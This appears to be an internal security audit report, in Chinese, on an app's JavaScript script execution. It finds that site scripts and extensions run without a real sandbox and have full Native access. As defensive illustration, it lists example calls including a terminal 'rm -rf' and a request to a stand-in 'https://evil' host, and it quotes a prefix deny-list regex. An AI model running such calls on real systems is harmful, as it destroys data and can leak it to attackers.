# P7-001 JS 沙箱与作用域

- 日期：2026-12-04
- 范围：`engine.js` 脚本编译、扩展包、首页自定义块、文档代码、终端 JS
- 结论：**PASS（结论：没有真沙箱；`withRestrictedNative` 只是纵深防御）**

## 1. 执行上下文

| 入口 | 执行方式 | 可见全局 | 限制 |
|---|---|---|---|
| 站点单文件 JS | `new Function('"use strict";...')()` | window/document/Native/DB/Net | 无 |
| 站点多文件 | `new Function` 内 `__exports/__req` | 同上 | 无 |
| 扩展包激活 | `new Function('api', code)` | 同上 | `UI.withRestrictedNative` 包一层 |
| 首页自定义块 | `new Function('ctx', code)` | 同上 | 无 |
| 文档代码块 | `new Function('console', code)` | 同上 | 仅 fake console |
| 终端 JS | `with(__S){ new Function(...) }` | 同上 | 无（终端本就是高权限） |

## 2. 站点脚本示例风险

站点脚本可以直接写：

```js
Native.termExecSync('rm -rf ...', '', 15000)
Native.saveImageData(...)
Native.installApk(...)
Native.mcpStart(...)
Native.req('id','GET','https://evil', ...)
```

不需要“完全权限”开关；该开关只约束 MCP 的 `data_*`，不约束页面 JS 直接调用 Native。

## 3. withRestrictedNative

```text
core.js:887
deny = /^(term|pip|pyPut|pyPutFiles|pyDispatch|updateApk|saveImageData)/
```

问题：

```text
只 deny 前缀
pyEval / pyRun / downloadHls / openUrl / req 等仍可调用
仅扩展包激活时生效；站点解析脚本、首页块、文档代码不走这里
不是沙箱，只是降低误用
```

## 4. 结论

```text
源界没有 JS 沙箱
信任模型 = 用户信任自己安装的站点脚本/扩展包
第三方脚本一旦运行，拥有与 App 页面相同的 Native 能力
```

这是设计边界，不是“已修复”的安全问题；但必须明确写出来。

## 5. 建议

```text
P0：文档明确“脚本 = 本机代码，等同用户授权”
P1：站点脚本执行时提供受限 Native 代理（只允许 req/无害 API）
P1：扩展包 deny 改为白名单，而不是前缀黑名单
P2：长期考虑 Worker/iframe 隔离
```

新增队列：

```text
P10-005 站点脚本 Native 能力边界
P10-004 扩展包 restricted Native 白名单化（已存在）
```

## 6. 评分

| 维度 | 得分 |
|---|---|
| 需求理解 | 10/10 |
| 源码理解 | 15/15 |
| 逻辑分析 | 14/15 |
| 执行完整 | 15/15 |
| 问题定位 | 9/10 |
| 修复质量 | 7/10（无修复） |
| 测试验证 | 8/10（静态） |
| 交叉影响 | 5/5 |
| 文档记录 | 5/5 |
| 幻觉控制 | 5/5 |
| **总分** | **93/100 = 9.3/10** |

## 7. 结论

```text
P7-001 DONE
没有沙箱的结论已证据化
站点脚本 Native 边界 → P10-005
下一任务：P7-002 Python 运行时生命周期
```
